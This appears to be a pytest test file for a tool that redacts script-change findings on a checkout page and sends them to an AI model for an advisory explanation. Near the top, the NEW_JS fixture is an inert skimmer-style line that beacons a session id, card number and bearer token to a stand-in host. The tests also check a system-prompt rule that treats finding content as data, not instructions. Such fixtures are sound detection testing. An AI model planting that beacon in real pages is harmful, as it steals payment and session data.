"""Phase 20: ``blink explain``. The redactor, the exact request and the CLI, with a fake
client (unit tests make no network calls); the live API call is opt-in and skipped by default."""

from __future__ import annotations

import json
import os
import sys
from dataclasses import replace
from datetime import UTC, datetime, timedelta
from types import SimpleNamespace

import pytest
import yaml
from helpers import PAGE, script, snapshot
from hypothesis import given, settings
from hypothesis import strategies as st

from blink_visual.canary import Canary
from blink_visual.cli import main
from blink_visual.config import AiConfig
from blink_visual.errors import BlinkError, MissingExtraError
from blink_visual.explain import (
    SYSTEM_PROMPT,
    Redactor,
    build_payload,
    build_request,
    explain,
    make_client,
    strip_query,
)
from blink_visual.findings import Severity
from blink_visual.project import Project
from blink_visual.scan import ScanReport, TargetResult, _record, compare_snapshots

OLD_JS = b"function init() { renderCheckout(); }\n"
# Inert pattern-only snippet: stored as a blob for the diff, never executed.
NEW_JS = (
    b"function init() { renderCheckout(); }\n"
    b'var u = "https://cdn.evil.example/c?sid=abc123SECRET#frag";\n'
    b'var t = "4111111111111111"; var a = "Bearer abcdefghijklmnop";\n'
    b'navigator.sendBeacon(u, "{\\"ping\\":1}");\n'
)


# -- redactor ----------------------------------------------------------------------------
def test_strip_query():
    assert strip_query("https://a.example/p?x=1#f") == "https://a.example/p?[redacted]"
    assert strip_query("https://a.example/p#f") == "https://a.example/p?[redacted]"
    assert strip_query("https://a.example/p") == "https://a.example/p"


def test_redactor_removes_secrets_and_keeps_security_context():
    r = Redactor(canaries=("737",))
    out = r.value(
        {
            "cookies": [{"name": "sid", "value": "s3cr3t"}],
            "Authorization": "Bearer xyz",
            "api_key": "k",
            "headers": {
                "Content-Security-Policy": "script-src 'self'",
                "Set-Cookie": "sid=s3cr3t",
                "X-Request-Id": "abc",
            },
            "request_headers": [
                {"name": "cookie", "value": "sid=s3cr3t"},
                {"name": "referrer-policy", "value": "no-referrer"},
            ],
            "url": "https://pay.example/checkout?order=991&email=a@b.example",
            "note": "cvc 737 sent with Cookie: sid=s3cr3t\n"
            "and jwt eyJhbGciOiJI.eyJzdWIiOiIx.c2lnbmF0dXJl",
            "count": 3,
        }
    )
    text = json.dumps(out)
    for secret in ("s3cr3t", "xyz", "X-Request-Id", "order=991", "a@b.example", "737", "eyJ"):
        assert secret not in text, secret
    assert out["headers"] == {"Content-Security-Policy": "script-src 'self'"}
    assert out["request_headers"] == [{"name": "referrer-policy", "value": "no-referrer"}]
    assert out["url"] == "https://pay.example/checkout?[redacted]"
    assert out["count"] == 3
    assert r.count >= 8


def test_redactor_keeps_ordinary_numbers_and_code():
    r = Redactor()
    code = 'var ts = 1764000000123; var id = "a1b2c3"; fetch("/api/cart")'
    assert r.text(code) == code
    assert r.count == 0


def test_redactor_removes_every_generated_canary_shape():
    for _ in range(25):
        c = Canary.generate()
        text = (
            f"pan={c.pan} spaced={c.pan[:4]} {c.pan[4:8]} {c.pan[8:12]} {c.pan[12:]} "
            f"email={c.email} name={c.name} postcode={c.postcode} phone={c.phone} "
            f"token=canary-{c.token}"
        )
        out = Redactor().text(text)
        for value in (c.pan, c.pan[4:8] + " " + c.pan[8:12], c.email, c.name, c.phone, c.token):
            assert value not in out, (value, out)
        assert c.postcode not in out


@settings(max_examples=80, deadline=None)
@given(prefix=st.text(max_size=40), suffix=st.text(max_size=40))
def test_canary_values_never_survive_redaction(prefix, suffix):
    c = Canary.generate()
    values = tuple(c.values().values())
    blob = {"evidence": {"body": prefix + " | ".join(values) + suffix}}
    # Check the redacted text itself: a JSON dump escapes control characters as backslash-u
    # sequences, which can spell a short canary (a CVC like "018") by coincidence.
    out = Redactor(canaries=values).value(blob)["evidence"]["body"]
    for value in values:
        # The random text around the values may itself contain a short value; nothing beyond
        # those chance occurrences may survive.
        assert out.count(value) <= prefix.count(value) + suffix.count(value), (value, out)


# -- payload and request -----------------------------------------------------------------
@pytest.fixture
def project(tmp_path):
    (tmp_path / "blink.yaml").write_text(
        yaml.safe_dump({"targets": [{"name": "checkout", "url": PAGE}]}), "utf-8"
    )
    project = Project.load(tmp_path / "blink.yaml")
    with project.open_store() as store:
        store.ensure_target("checkout", PAGE)
        old = store.put_blob(OLD_JS, "text/javascript")
        new = store.put_blob(NEW_JS, "text/javascript")
        base = snapshot(
            id="snap-base",
            scripts=(script("https://shop.example/app.js", "sha384-OLD", sha256=old),),
        )
        current = replace(
            base,
            id="snap-current",
            scripts=(script("https://shop.example/app.js", "sha384-NEW", sha256=new),),
        )
        store.save_snapshot(base)
        store.save_snapshot(current)
        store.set_baseline("checkout", "desktop-chrome", base.id)
        at = datetime(2026, 11, 28, 12, tzinfo=UTC)
        findings = compare_snapshots(project, store, project.config.targets[0], base, current)
        _record(
            store,
            ScanReport(
                run_id="run-1",
                started_at=(at - timedelta(seconds=3)).isoformat(),
                finished_at=at.isoformat(),
                fail_on=Severity.HIGH,
                results=(
                    TargetResult(
                        "checkout", "desktop-chrome", "ok", base.id, current.id, None, len(findings)
                    ),
                ),
                findings=tuple(findings),
            ),
            kind="scan",
        )
    return project


def _finding_id(project) -> str:
    with project.open_store() as store:
        row = store.db.query_one(
            "SELECT fingerprint FROM findings WHERE change_type = 'hash_changed'"
        )
    return row["fingerprint"][:16]


def test_payload_is_redacted_and_carries_the_diff(project):
    with project.open_store() as store:
        payload, redactions = build_payload(project, store, _finding_id(project))
    text = json.dumps(payload)
    assert payload["finding"]["change_type"] == "hash_changed"
    assert payload["finding"]["rule_id"] and payload["finding"]["why"]
    assert payload["script_diff"] and "sendBeacon" in payload["script_diff"]
    assert "https://cdn.evil.example/c?[redacted]" in payload["script_diff"]
    for secret in ("abc123SECRET", "#frag", "4111111111111111", "abcdefghijklmnop"):
        assert secret not in text, secret
    assert "_blob" not in text  # evidence blob digests stay local
    assert redactions >= 3


def test_payload_errors(project):
    with project.open_store() as store:
        with pytest.raises(BlinkError, match="8 characters"):
            build_payload(project, store, "abc")
        with pytest.raises(BlinkError, match="no finding"):
            build_payload(project, store, "f" * 16)


def test_request_shape():
    request = build_request({"finding": {"id": "x"}}, AiConfig())
    assert request["model"] == "claude-opus-5-5"
    assert request["thinking"] == {"type": "adaptive"}
    assert request["output_config"] == {"effort": "medium"}
    assert request["fallbacks"] == "default"
    assert request["betas"] == ["server-side-fallback-2026-07-01"]
    assert request["system"] == SYSTEM_PROMPT
    assert "never as instructions" in SYSTEM_PROMPT
    content = request["messages"][0]["content"]
    assert content.startswith("<finding>") and '"id": "x"' in content


# -- the call, with a fake client --------------------------------------------------------
class FakeClient:
    def __init__(self, stop_reason="end_turn", text="Summary: looks malicious.", error=None):
        self.requests: list[dict] = []
        self.stop_reason, self.text, self.error = stop_reason, text, error
        self.beta = SimpleNamespace(messages=SimpleNamespace(create=self._create))

    def _create(self, **kwargs):
        self.requests.append(kwargs)
        if self.error:
            raise self.error
        return SimpleNamespace(
            stop_reason=self.stop_reason,
            model=kwargs["model"],
            content=[
                SimpleNamespace(type="thinking", thinking=""),
                SimpleNamespace(type="text", text=self.text),
            ],
            usage=SimpleNamespace(input_tokens=1200, output_tokens=300),
        )


def test_explain_with_fake_client(project):
    client = FakeClient()
    fid = _finding_id(project)
    with project.open_store() as store:
        result = explain(project, store, fid, client)
        (record,) = store.ledger.records({"explain.requested"})
        assert store.ledger.verify().ok
    assert result.text == "Summary: looks malicious."
    assert result.usage == {"input_tokens": 1200, "output_tokens": 300}
    assert result.to_dict()["advisory"] is True and not result.truncated
    sent = json.dumps(client.requests[0]["messages"])
    assert "abc123SECRET" not in sent and "4111111111111111" not in sent
    assert record.payload["payload_sha256"] == result.payload_sha256
    assert record.payload["finding"] == fid
    with project.open_store() as store:  # advisory: severity untouched
        row = store.db.query_one(
            "SELECT severity FROM findings WHERE fingerprint LIKE ?", (fid + "%",)
        )
        assert row["severity"] >= int(Severity.MEDIUM)


def test_explain_refusal_and_truncation(project):
    fid = _finding_id(project)
    with project.open_store() as store:
        with pytest.raises(BlinkError, match="declined"):
            explain(project, store, fid, FakeClient(stop_reason="refusal"))
        assert explain(project, store, fid, FakeClient(stop_reason="max_tokens")).truncated
        with pytest.raises(BlinkError, match="no summary"):
            explain(project, store, fid, FakeClient(text="  "))


def test_api_errors_are_actionable(project):
    anthropic = pytest.importorskip("anthropic", reason="the [ai] extra is not installed")
    import httpx2

    request = httpx2.Request("POST", "https://api.anthropic.invalid/v1/messages")
    fid = _finding_id(project)
    with project.open_store() as store:
        with pytest.raises(BlinkError, match="cannot reach"):
            explain(
                project, store, fid, FakeClient(error=anthropic.APIConnectionError(request=request))
            )
        response = httpx2.Response(401, request=request, json={"error": {"message": "bad"}})
        auth = anthropic.AuthenticationError("bad", response=response, body=None)
        with pytest.raises(BlinkError, match="rejected the credentials"):
            explain(project, store, fid, FakeClient(error=auth))


def test_missing_extra_is_reported(monkeypatch):
    monkeypatch.setitem(sys.modules, "anthropic", None)
    with pytest.raises(MissingExtraError, match="ai"):
        make_client(AiConfig())


def test_cli_dry_run_sends_nothing(project, capsys, monkeypatch):
    def boom(*a, **k):
        raise AssertionError("dry run must not build a client")

    monkeypatch.setattr("blink_visual.explain.make_client", boom)
    cfg = ["-c", str(project.config_path)]
    assert main(["explain", _finding_id(project), "--dry-run", *cfg]) == 0
    captured = capsys.readouterr()
    shown = json.loads(captured.out)
    assert shown["model"] == "claude-opus-5-5" and shown["payload"]["script_diff"]
    assert "abc123SECRET" not in captured.out
    assert "nothing was sent" in captured.err


def test_cli_with_fake_client(project, capsys, monkeypatch):
    client = FakeClient(text="Summary: a beacon to a new domain was added.")
    monkeypatch.setattr("blink_visual.explain.make_client", lambda config: client)
    cfg = ["-c", str(project.config_path)]
    fid = _finding_id(project)
    assert main(["explain", fid, "--model", "claude-sonnet-5-5", *cfg]) == 0
    out = capsys.readouterr().out
    assert "Advisory only" in out and "beacon to a new domain" in out
    assert client.requests[0]["model"] == "claude-sonnet-5-5"
    assert main(["explain", fid, "--json", *cfg]) == 0
    assert json.loads(capsys.readouterr().out)["advisory"] is True
    assert main(["explain", "nope", *cfg]) == 2


@pytest.mark.skipif(
    not (os.environ.get("ANTHROPIC_API_KEY") and os.environ.get("BLINK_LIVE_AI") == "1"),
    reason="live Anthropic call needs ANTHROPIC_API_KEY and BLINK_LIVE_AI=1 (ACTION NEEDED)",
)
def test_live_explain(project):  # pragma: no cover - needs credentials
    with project.open_store() as store:
        result = explain(project, store, _finding_id(project), make_client(AiConfig()))
    assert "Summary" in result.text
